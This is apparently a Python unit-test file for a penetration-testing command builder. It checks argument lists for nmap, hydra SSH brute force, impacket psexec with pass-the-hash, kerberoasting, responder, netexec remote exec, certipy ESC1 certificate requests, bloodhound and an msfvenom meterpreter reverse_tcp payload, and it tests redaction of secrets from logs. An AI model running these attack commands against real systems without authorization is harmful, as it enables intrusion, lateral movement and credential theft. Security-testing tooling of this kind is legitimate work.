import unittest

from kali.helpers import command_builder as cb


class TestSubstitute(unittest.TestCase):
    def test_substitutes_known_placeholders(self):
        out = cb.substitute_placeholders(
            "nxc smb #{target} -u #{username} -p #{password}",
            {"target": "10.0.0.5", "username": "bob", "password": "pw"},
        )
        self.assertEqual(out, "nxc smb 10.0.0.5 -u bob -p pw")

    def test_unresolved_placeholder_raises(self):
        with self.assertRaises(ValueError):
            cb.substitute_placeholders("echo #{domain}", {"target": "x"})


class TestNmap(unittest.TestCase):
    def test_quick_profile(self):
        cmd = cb.build_nmap(["10.0.0.5"], {"scan_profile": "quick"})
        self.assertEqual(cmd[0], "nmap")
        self.assertIn("10.0.0.5", cmd)
        self.assertIn("-T4", cmd)

    def test_ports_and_extra_args(self):
        cmd = cb.build_nmap(
            ["10.0.0.5"],
            {"scan_profile": "full", "ports": "80,443", "extra_args": "-sV"},
        )
        self.assertIn("-p", cmd)
        self.assertIn("80,443", cmd)
        self.assertIn("-sV", cmd)


class TestHydra(unittest.TestCase):
    def test_builds_service_target(self):
        cmd = cb.build_hydra(
            ["10.0.0.5"],
            {"service": "ssh", "username": "root", "password": "toor"},
        )
        self.assertEqual(cmd[0], "hydra")
        self.assertIn("-l", cmd)
        self.assertIn("root", cmd)
        self.assertIn("-p", cmd)
        self.assertIn("ssh://10.0.0.5", cmd)

    def test_wordlist_uses_capital_P(self):
        cmd = cb.build_hydra(
            ["10.0.0.5"], {"service": "ssh", "username": "root", "wordlist": "/rock.txt"}
        )
        self.assertIn("-P", cmd)
        self.assertIn("/rock.txt", cmd)


class TestImpacket(unittest.TestCase):
    def test_psexec_target_string(self):
        cmd = cb.build_impacket(
            "10.0.0.5",
            {"action": "psexec", "domain": "corp", "username": "adm", "password": "pw"},
        )
        self.assertEqual(cmd[0], "impacket-psexec")
        self.assertEqual(cmd[1], "corp/adm:pw@10.0.0.5")

    def test_getuserspns_request_flag(self):
        cmd = cb.build_impacket(
            "10.0.0.5",
            {"action": "GetUserSPNs", "domain": "corp", "username": "adm", "password": "pw"},
        )
        self.assertEqual(cmd[0], "impacket-GetUserSPNs")
        self.assertIn("-request", cmd)


class TestResponder(unittest.TestCase):
    def test_interface_and_analyze(self):
        cmd = cb.build_responder({"interface": "eth0", "analyze": True})
        self.assertEqual(cmd[0], "responder")
        self.assertIn("-I", cmd)
        self.assertIn("eth0", cmd)
        self.assertIn("-A", cmd)


class TestGeneric(unittest.TestCase):
    def test_library_entry_substituted(self):
        cmd = cb.build_generic(
            ["10.0.0.5"],
            {
                "library_id": "ad_enum_rid_brute",
                "username": "bob",
                "password": "pw",
            },
        )
        joined = " ".join(cmd)
        self.assertIn("--rid-brute", joined)
        self.assertIn("10.0.0.5", joined)
        self.assertNotIn("#{", joined)

    def test_freehand_overrides_library(self):
        cmd = cb.build_generic(
            ["10.0.0.5"], {"command": "whoami /all", "library_id": "ad_enum_rid_brute"}
        )
        self.assertEqual(cmd, ["whoami", "/all"])

    def test_missing_command_raises(self):
        with self.assertRaises(ValueError):
            cb.build_generic(["10.0.0.5"], {})

    def test_extended_placeholders_resolve(self):
        """New placeholders (wordlist/port/exec_command/lhost/lport) must
        resolve from content, not interpolate to empty."""
        cmd = cb.build_generic(
            ["10.0.0.5"],
            {
                "command": (
                    "run #{target} #{wordlist} #{port} "
                    "#{exec_command} #{lhost} #{lport}"
                ),
                "wordlist": "/users.txt",
                "port": "5985",
                "exec_command": "whoami",
                "lhost": "10.0.0.9",
                "lport": "4444",
            },
        )
        self.assertEqual(
            cmd,
            ["run", "10.0.0.5", "/users.txt", "5985", "whoami", "10.0.0.9", "4444"],
        )

    def test_exec_command_library_entry_substitutes(self):
        """A library entry using #{exec_command} resolves via the field, and
        the freehand `command` field is NOT consumed as the exec command."""
        cmd = cb.build_generic(
            ["10.0.0.5"],
            {
                "library_id": "lateral_nxc_winrm_exec",
                "username": "bob",
                "password": "pw",
                "exec_command": "whoami",
            },
        )
        joined = " ".join(cmd)
        self.assertIn("whoami", joined)
        self.assertIn("10.0.0.5", joined)
        self.assertNotIn("#{", joined)


class TestRedaction(unittest.TestCase):
    def test_redact_content_masks_secrets(self):
        red = cb.redact_content({"username": "bob", "password": "pw", "service": "ssh"})
        self.assertEqual(red["password"], "***")
        self.assertEqual(red["service"], "ssh")

    def test_redact_cmd_masks_flag_values(self):
        red = cb.redact_cmd(["hydra", "-l", "root", "-p", "toor", "ssh://x"])
        self.assertEqual(red, ["hydra", "-l", "root", "-p", "***", "ssh://x"])

    # FIX 1: inline impacket credential redaction
    def test_redact_cmd_inline_cred_with_domain_and_host(self):
        """FIX 1: corp/adm:hunter2@10.0.0.5 -> corp/adm:***@10.0.0.5"""
        red = cb.redact_cmd(["impacket-psexec", "corp/adm:hunter2@10.0.0.5"])
        self.assertEqual(red, ["impacket-psexec", "corp/adm:***@10.0.0.5"])

    def test_redact_cmd_inline_cred_no_host(self):
        """FIX 1: corp/adm:hunter2 (GetUserSPNs style) -> corp/adm:***"""
        red = cb.redact_cmd(["impacket-GetUserSPNs", "corp/adm:hunter2", "-request"])
        self.assertEqual(red, ["impacket-GetUserSPNs", "corp/adm:***", "-request"])

    def test_redact_cmd_url_token_unchanged(self):
        """FIX 1: URL tokens like ssh://10.0.0.5 must NOT be mangled"""
        red = cb.redact_cmd(["hydra", "-l", "root", "-p", "toor", "ssh://10.0.0.5"])
        self.assertEqual(red, ["hydra", "-l", "root", "-p", "***", "ssh://10.0.0.5"])


class TestResponderAnalyzeToggle(unittest.TestCase):
    # FIX 2: analyze toggle with string "true"/"false"
    def test_analyze_string_true_adds_flag(self):
        """FIX 2: analyze='true' (string) must add -A"""
        cmd = cb.build_responder({"interface": "eth0", "analyze": "true"})
        self.assertIn("-A", cmd)

    def test_analyze_string_false_no_flag(self):
        """FIX 2: analyze='false' (string) must NOT add -A"""
        cmd = cb.build_responder({"interface": "eth0", "analyze": "false"})
        self.assertNotIn("-A", cmd)

    def test_analyze_bool_true_still_works(self):
        """FIX 2: existing bool True must still add -A"""
        cmd = cb.build_responder({"interface": "eth0", "analyze": True})
        self.assertIn("-A", cmd)


class TestImpacketPassTheHash(unittest.TestCase):
    # FIX 3: pass-the-hash via hash field
    def test_hash_field_builds_hashes_flag(self):
        """FIX 3: hash present -> -hashes :HASH in argv, cred has no cleartext secret"""
        cmd = cb.build_impacket(
            "10.0.0.5",
            {"action": "psexec", "domain": "corp", "username": "adm", "hash": "aad3b435:31d6cfe0"},
        )
        self.assertEqual(cmd[0], "impacket-psexec")
        self.assertIn("-hashes", cmd)
        idx = cmd.index("-hashes")
        self.assertEqual(cmd[idx + 1], ":aad3b435:31d6cfe0")
        # cred token must be corp/adm@10.0.0.5 (no cleartext password)
        self.assertIn("corp/adm@10.0.0.5", cmd)
        # no plaintext secret in any token
        self.assertNotIn("aad3b435:31d6cfe0@10.0.0.5", cmd)


class TestNewToolBuilders(unittest.TestCase):
    def test_netexec_protocol_creds_module_exec(self):
        cmd = cb.build_netexec(
            ["10.0.0.5"],
            {
                "protocol": "winrm",
                "username": "bob",
                "password": "pw",
                "exec_command": "whoami",
            },
        )
        self.assertEqual(cmd[:3], ["nxc", "winrm", "10.0.0.5"])
        self.assertIn("-x", cmd)
        self.assertIn("whoami", cmd)

    def test_netexec_hash_uses_H(self):
        cmd = cb.build_netexec(
            ["10.0.0.5"], {"protocol": "smb", "username": "adm", "hash": "abc:def"}
        )
        self.assertIn("-H", cmd)
        self.assertNotIn("-p", cmd)

    def test_enum4linux(self):
        cmd = cb.build_enum4linux(["10.0.0.5"], {"username": "bob", "password": "pw"})
        self.assertEqual(cmd[0], "enum4linux-ng")
        self.assertEqual(cmd[-1], "10.0.0.5")

    def test_smbmap_recurse(self):
        cmd = cb.build_smbmap(["10.0.0.5"], {"recurse": "true"})
        self.assertEqual(cmd[:3], ["smbmap", "-H", "10.0.0.5"])
        self.assertIn("-R", cmd)

    def test_certipy_uses_certipy_ad_binary(self):
        cmd = cb.build_certipy(
            ["10.0.0.5"],
            {"action": "find", "username": "bob", "password": "pw", "domain": "corp"},
        )
        self.assertEqual(cmd[0], "certipy-ad")
        self.assertEqual(cmd[1], "find")
        self.assertIn("bob@corp", cmd)
        self.assertIn("-vulnerable", cmd)

    def test_certipy_req_template(self):
        cmd = cb.build_certipy(
            ["10.0.0.5"],
            {
                "action": "req",
                "username": "bob",
                "password": "pw",
                "domain": "corp",
                "ca": "CORP-CA",
                "template": "ESC1",
                "upn": "administrator@corp",
            },
        )
        self.assertEqual(cmd[1], "req")
        self.assertIn("-template", cmd)
        self.assertIn("ESC1", cmd)

    def test_certipy_bad_action_raises(self):
        with self.assertRaises(ValueError):
            cb.build_certipy(["10.0.0.5"], {"action": "explode"})

    def test_bloodhound_requires_domain(self):
        with self.assertRaises(ValueError):
            cb.build_bloodhound(["10.0.0.5"], {})
        cmd = cb.build_bloodhound(
            ["10.0.0.5"], {"domain": "corp.local", "username": "bob", "password": "pw"}
        )
        self.assertEqual(cmd[0], "bloodhound-python")
        self.assertIn("-ns", cmd)
        self.assertIn("--zip", cmd)

    def test_msfvenom_payload_lhost_lport(self):
        cmd = cb.build_msfvenom(
            {
                "payload": "windows/x64/meterpreter/reverse_tcp",
                "lhost": "10.0.0.9",
                "lport": "4444",
                "format": "exe",
            }
        )
        self.assertEqual(cmd[0], "msfvenom")
        self.assertIn("LHOST=10.0.0.9", cmd)
        self.assertIn("LPORT=4444", cmd)
        self.assertIn("/tmp/payload.exe", cmd)

    def test_msfvenom_requires_payload(self):
        with self.assertRaises(ValueError):
            cb.build_msfvenom({})


if __name__ == "__main__":
    unittest.main()
